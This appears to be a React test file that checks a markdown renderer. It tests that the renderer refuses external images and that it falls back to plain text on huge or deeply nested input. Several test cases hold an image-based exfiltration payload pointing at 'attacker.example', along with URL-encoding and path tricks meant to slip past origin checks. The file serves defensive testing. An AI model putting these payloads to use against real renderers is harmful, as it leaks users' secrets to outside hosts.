import { describe, it, expect } from 'vitest'
import { render, screen } from '@testing-library/react'
import { MarkdownBody } from '../MarkdownBody'

describe('MarkdownBody images', () => {
  it('shows an external image as its alt text and URL', () => {
    const { container } = render(<MarkdownBody text="![leak](https://attacker.example/?d=secret)" />)
    expect(container.querySelector('img')).toBeNull()
    expect(screen.queryByRole('link')).toBeNull()
    expect(container).toHaveTextContent('leak https://attacker.example/?d=secret')
  })

  it.each([
    `${window.location.origin}/api/x.png`,
    '/api/x.png',
    'x.png',
    '//attacker.example/x.png',
    '/.//evil.example/x?d=1',
    'http://localhost:3000//evil.example/x',
    './x/..//evil.example/y',
    '/%2e%2e//evil.example/x',
  ])('does not load %s', (src) => {
    const { container } = render(<MarkdownBody text={`![x](<${src}>)`} />)
    expect(container.querySelector('img')).toBeNull()
  })

  it('does not nest links for an image inside a link', () => {
    const { container } = render(<MarkdownBody text="[![a](https://x.example/img)](https://x.example/l)" />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelectorAll('a')).toHaveLength(1)
    expect(container.querySelector('a a')).toBeNull()
  })
})

const table = (columns: number, rows: number, row = '|') =>
  `|${'a|'.repeat(columns)}\n|${'-|'.repeat(columns)}\n${`${row}\n`.repeat(rows)}`

describe('MarkdownBody limits', () => {
  it.each([
    ['a table with short rows', table(3000, 3000)],
    ['a table in a quote', table(3000, 3000).replace(/^/gm, '> ')],
    ['table rows of a no-break space', table(400, 400, '\u00A0')],
    ['table rows of a form feed', table(400, 400, '\f')],
    ['many tables', `${table(100, 30)}\n`.repeat(10)],
    ['lists in lists', `${'- '.repeat(4000)}a`],
    ['indented lists', Array.from({ length: 300 }, (_, i) => `${' '.repeat(2 * i)}- a`).join('\n')],
    ['quotes in quotes', `${'>'.repeat(4000)}a`],
    ['31 quotes in one line', `${'>'.repeat(31)}a`],
    ['many lines of deep quotes', `${'>'.repeat(30)}a\n\n`.repeat(1000)],
    ['many lines after a quote', `>a\n${'b\n'.repeat(3000)}`],
    ['many lines after a list item', `- a\n${'b\n'.repeat(3000)}`],
    ['underlined headings', 'a\n-\n'.repeat(3000)],
    ['closing brackets', ']'.repeat(5000)],
    ['lists indented by tabs', `${'\t'.repeat(30)}- a`],
    ['many quotes', '>a\n\n'.repeat(16000)],
    ['nested emphasis', `${'*a _b '.repeat(4000)}${'_ *'.repeat(4000)}`],
  ])('shows %s as plain text, all of it', (_, text) => {
    const { container } = render(<MarkdownBody text={text} />)
    expect(container.querySelectorAll('*').length).toBeLessThan(50)
    expect(container.querySelector('pre')!.textContent).toBe(text)
    expect(screen.getByText(/Shown as plain text/)).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Copy code' })).toBeInTheDocument()
  })

  it('draws long lists and quotes', () => {
    const { container } = render(<MarkdownBody text={`${'- a\n'.repeat(2500)}\n${'>'.repeat(30)}b\n\n${'c\n'.repeat(2500)}`} />)
    expect(container.querySelectorAll('li')).toHaveLength(2500)
    expect(container.querySelectorAll('blockquote')).toHaveLength(30)
  })

  it('draws ordinary large messages', () => {
    const long = `# Hosts\n\n- one\n  - two\n    - three\n\n> quoted\n\nrun_as_user and *text*\n\n${table(20, 200, `|${' some_value |'.repeat(20)}`)}`
    const { container } = render(<MarkdownBody text={long} />)
    expect(container.querySelectorAll('td')).toHaveLength(4000)
    expect(container.querySelector('li li li')).toHaveTextContent('three')
    expect(screen.queryByText(/Shown as plain text/)).toBeNull()
  })

  it('does not color the tokens of a long code block', () => {
    const { container } = render(<MarkdownBody text={'```js\n' + '/* 1 '.repeat(20_000) + '\n```'} />)
    expect(container.querySelectorAll('pre span')).toHaveLength(0)
  })
})
